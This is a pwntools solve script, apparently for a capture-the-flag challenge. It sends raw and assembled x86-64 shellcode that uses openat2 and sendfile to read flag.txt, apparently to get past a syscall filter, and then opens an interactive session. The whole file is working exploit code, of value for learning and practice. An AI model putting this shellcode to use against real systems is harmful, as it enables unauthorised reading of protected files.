from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./challenge"
exe = ELF(_path)
_gad = ["bingad.txt", "libgad.txt"]

context.binary = ELF(_path, checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

chall = conn()

def _sendline(_rgx, _data):
    chall.sendlineafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    payload = b'H\xc7\xc0\x02\x00\x00\x00PH1\xc0PPH\x8d\x14$I\xc7\xc2\x18\x00\x00\x00H\xc7\xc0./\x00\x00PH\x8d4$H\xc7\xc7\x9c\xff\xff\xffH\xc7\xc0\xb5\x01\x00\x00\x0f\x05'
    payload += asm  (f'''
                    xor rax, rax
                    push rax
                    push rax
                    push rax
                    lea rdx, [rsp]
                    mov r10, 24
                    mov rax, {int.from_bytes('flag.txt'.encode(), 'little')}
                    push rax
                    lea rsi, [rsp]
                    mov rdi, 3
                    mov rax, 0x1b5
                    syscall
                    ''')
    payload += b'A\xba\x01\x02\x01\x01A\x81\xf2\x01\x03\x01\x01j\x01_1\xd2j\x04^j(X\x0f\x05'
    _sendline(b'Some gift for you: ', payload)
    check()

if __name__ == "__main__":
    main()
